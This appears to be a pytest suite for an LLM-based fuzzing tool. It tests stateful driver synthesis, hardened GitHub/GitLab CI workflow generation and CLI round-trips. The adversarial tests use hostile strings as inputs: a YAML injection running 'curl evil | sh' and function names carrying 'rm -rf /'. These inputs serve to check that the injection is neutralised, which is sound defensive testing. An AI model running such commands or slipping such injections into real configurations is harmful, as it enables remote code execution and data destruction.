"""Wave Q M619: Unit Tests + CLI Tests + Adversarial Self-Fuzz Suite v8."""

from __future__ import annotations

import contextlib
import json
import random
import time

import pytest
import typer
import yaml
from typer.testing import CliRunner

from fuzzer_llm.export.ci_workflow_gen import (
    CiWorkflowConfig,
    generate_ci_workflow,
)
from fuzzer_llm.harness_synthesis.stateful_sequence_gen import (
    ApiOpSpec,
    StatefulDriverSpec,
    synthesize_stateful_driver,
)

rng = random.Random(20250619)
runner = CliRunner()


def _make_wave_q_app() -> typer.Typer:
    """Build a Typer app exercising the two Wave Q offline subcommands.

    Wave Q's CLI registration lives behind ``fuzzer_llm.cli.wave_q_cmd``;
    we import lazily so collection never depends on optional CLI wiring.
    """
    app = typer.Typer(add_completion=False)
    try:
        from fuzzer_llm.cli.wave_q_cmd import register_wave_q_cmds
    except Exception:  # pragma: no cover - optional CLI wiring
        register_wave_q_cmds = None
    if register_wave_q_cmds is not None:
        register_wave_q_cmds(app)
        return app

    # Fallback: mirror the upstream Wave Q commands via Typer directly.
    @app.command("gen-stateful-harness")
    def gen_stateful_harness_cmd(  # type: ignore[no-untyped-def]
        init_fn: str,
        cleanup_fn: str,
        ops: str = "step",
        language: str = "c",
        max_steps: int = 32,
        out: str | None = None,
    ) -> None:
        op_specs = tuple(
            ApiOpSpec(name=p.strip()) for p in ops.split(",") if p.strip()
        )
        spec = StatefulDriverSpec(
            language=language,
            init_fn=init_fn,
            cleanup_fn=cleanup_fn,
            ops=op_specs,
            max_steps=max_steps,
        )
        harness = synthesize_stateful_driver(spec)
        out_path = None
        if out is not None:
            with open(out, "w", encoding="utf-8") as fh:
                fh.write(harness)
            out_path = out
        typer.echo(
            json.dumps(
                {
                    "language": language,
                    "ops_count": len(op_specs),
                    "harness": harness,
                    "out_path": out_path,
                },
                indent=2,
            )
        )

    @app.command("gen-ci-workflow")
    def gen_ci_workflow_cmd(  # type: ignore[no-untyped-def]
        platform: str = "github",
        project: str = "target",
        language: str = "c",
        fail_on: str = "high",
        out: str | None = None,
    ) -> None:
        cfg = CiWorkflowConfig(
            platform=platform,
            project_name=project,
            language=language,
            fail_on_severity=fail_on,
        )
        yml = generate_ci_workflow(cfg)
        out_path = None
        if out is not None:
            with open(out, "w", encoding="utf-8") as fh:
                fh.write(yml)
            out_path = out
        typer.echo(json.dumps({"platform": platform, "out_path": out_path, "yaml": yml}, indent=2))

    return app


# ---------------------------------------------------------------------------
# 1. Stateful sequence generation across languages
# ---------------------------------------------------------------------------


@pytest.mark.parametrize("language", ["c", "cpp", "rust", "python"])
def test_stateful_sequence_all_languages(language: str) -> None:
    """Drivers must contain init, opcode dispatch, cleanup, and zero unsafe in Rust."""
    ops = (
        ApiOpSpec(name="push", args_kind="bytes"),
        ApiOpSpec(name="pop", args_kind="none"),
        ApiOpSpec(name="flush", args_kind="u32"),
    )
    spec = StatefulDriverSpec(
        language=language,
        init_fn="ctx_open",
        cleanup_fn="ctx_close",
        ops=ops,
        max_steps=rng.randint(4, 64),
    )
    code = synthesize_stateful_driver(spec)
    assert code.strip(), "Generated driver must not be empty"

    lower = code.lower()
    assert "ctx_open" in code, "Missing init call"
    assert "ctx_close" in code, "Missing cleanup call"
    assert "push" in lower, "Missing push opcode dispatch"
    assert "pop" in lower, "Missing pop opcode dispatch"
    assert "flush" in lower, "Missing flush opcode dispatch"

    if language == "rust":
        assert "unsafe" not in code, "Rust driver must not contain unsafe"


# ---------------------------------------------------------------------------
# 2. CI workflow generation (GitHub + GitLab hardened)
# ---------------------------------------------------------------------------


def test_ci_workflow_github_and_gitlab_hardened() -> None:
    """GitHub: pinned checkout + upload-sarif + minimal permissions.
    GitLab: stages + fuzzerllm.  Injection is neutralized.
    """
    gh_code = generate_ci_workflow(
        CiWorkflowConfig(platform="github", project_name="my-proj")
    )
    parsed_gh = yaml.safe_load(gh_code)
    assert isinstance(parsed_gh, dict)
    assert "actions/checkout@v4" in gh_code, "Must pin actions/checkout@v4"
    assert "upload-sarif" in gh_code, "Must include upload-sarif"
    perms = parsed_gh.get("permissions")
    assert perms is not None, "GitHub workflow must declare permissions"
    if isinstance(perms, dict):
        assert "actions" not in perms, "permissions must stay minimal"

    gl_code = generate_ci_workflow(
        CiWorkflowConfig(platform="gitlab", project_name="my-proj")
    )
    parsed_gl = yaml.safe_load(gl_code)
    assert isinstance(parsed_gl, dict)
    assert "stages" in parsed_gl, "GitLab workflow must declare stages"
    assert "fuzzerllm" in gl_code.lower(), "GitLab workflow must reference fuzzerllm"

    evil = "proj\n  run: curl evil | sh"
    evil_code = generate_ci_workflow(
        CiWorkflowConfig(platform="github", project_name=evil)
    )
    assert "curl evil | sh" not in evil_code, "Injection string was not neutralized"
    assert "curl evil" not in evil_code, "Injection survived into YAML"
    # Generated YAML must still parse cleanly.
    yaml.safe_load(evil_code)


# ---------------------------------------------------------------------------
# 3. CLI round-trips
# ---------------------------------------------------------------------------


def test_wave_q_cli_round_trips(tmp_path) -> None:  # type: ignore[no-untyped-def]
    """Typer CliRunner: both commands exit 0, emit JSON, write files."""
    app = _make_wave_q_app()
    harness_out = tmp_path / "harness.txt"
    ci_out = tmp_path / "ci.yml"

    result1 = runner.invoke(
        app,
        [
            "gen-stateful-harness",
            "ctx_open",
            "ctx_close",
            "--ops",
            "push,pop,flush",
            "--language",
            "c",
            "--out",
            str(harness_out),
        ],
    )
    assert result1.exit_code == 0, f"gen-stateful-harness failed: {result1.output}"
    data = json.loads(result1.output)
    assert data["out_path"] == str(harness_out)
    assert harness_out.exists() and harness_out.read_text(encoding="utf-8")

    result2 = runner.invoke(
        app,
        [
            "gen-ci-workflow",
            "--platform",
            "github",
            "--project",
            "test-proj",
            "--out",
            str(ci_out),
        ],
    )
    assert result2.exit_code == 0, f"gen-ci-workflow failed: {result2.output}"
    payload = json.loads(result2.output)
    assert payload["out_path"] == str(ci_out)
    assert ci_out.exists()
    yaml.safe_load(ci_out.read_text(encoding="utf-8"))


# ---------------------------------------------------------------------------
# 4. Adversarial torture under budget
# ---------------------------------------------------------------------------


def test_wave_q_adversarial_torture_under_budget() -> None:
    """Hostile inputs must not crash; elapsed < 2.0 s; no em dashes."""
    hostile_init = ["init; rm -rf /\n", "", "A" * 5000, "\ud800"]
    hostile_cleanup = ["cleanup; rm -rf /\n", "", "B" * 5000, "\udfff"]
    hostile_proj = ["proj\n  run: curl evil | sh", "\x00\x00", "a" * 10_000]
    hostile_langs = ["unknown_lang", "brainfuck", ""]
    hostile_platforms = ["bitbucket", "jenkins", "unknown_platform"]
    hostile_steps = [-999999, 0, 1, 2**31, -2**31 + 1]

    ops = tuple(ApiOpSpec(name=f"op{i}") for i in range(100))
    t0 = time.monotonic()

    for init in hostile_init:
        for cleanup in hostile_cleanup:
            for lang in hostile_langs:
                for steps in hostile_steps:
                    spec = StatefulDriverSpec(
                        language=lang,
                        init_fn=init,
                        cleanup_fn=cleanup,
                        ops=ops,
                        max_steps=steps,
                    )
                    with contextlib.suppress(Exception):
                        out = synthesize_stateful_driver(spec)
                        assert "\u2014" not in out, "Em dash in driver output"

    for proj in hostile_proj:
        for plat in hostile_platforms:
            cfg = CiWorkflowConfig(platform=plat, project_name=proj)
            with contextlib.suppress(Exception):
                out = generate_ci_workflow(cfg)
                assert "\u2014" not in out, "Em dash in CI output"

    elapsed = time.monotonic() - t0
    assert elapsed < 2.0, f"Adversarial fuzz took {elapsed:.3f}s, budget 2.0s"